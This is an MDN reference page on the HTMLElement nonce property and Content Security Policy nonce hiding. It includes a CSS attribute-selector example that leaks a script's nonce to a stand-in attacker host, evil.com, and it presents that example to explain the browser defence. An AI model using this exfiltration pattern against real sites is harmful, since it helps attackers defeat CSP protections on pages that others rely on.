# HTMLElement: nonce property

The **`nonce`** property of the `HTMLElement` interface returns the cryptographic number used once that is used by [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP) to determine whether a given fetch will be allowed to proceed.

In later implementations, elements only expose their `nonce` attribute to scripts (and not to side-channels like CSS attribute selectors).

## Examples

### Retrieving a nonce value

In the past, not all browsers supported the `nonce` IDL attribute, so a workaround is to try to use [`getAttribute`](https://developer.mozilla.org/en-US/docs/Web/API/Element/getAttribute) as a fallback:

```js
let nonce = script["nonce"] || script.getAttribute("nonce");
```

However, recent browsers version hide `nonce` values that are accessed this way (an empty string will be returned). The IDL property (`script['nonce']`) will be the only way to access nonces.

Nonce hiding helps prevent attackers from exfiltrating nonce data via mechanisms that can grab data from content attributes like this CSS selector:

```css
script[nonce~="whatever"] {
  background: url("https://evil.com/nonce?whatever");
}
```

---
Source: MDN Web Docs by Mozilla and contributors, https://developer.mozilla.org/docs/Web/API/HTMLElement/nonce. Licence: CC BY-SA 2.5, code examples CC0.
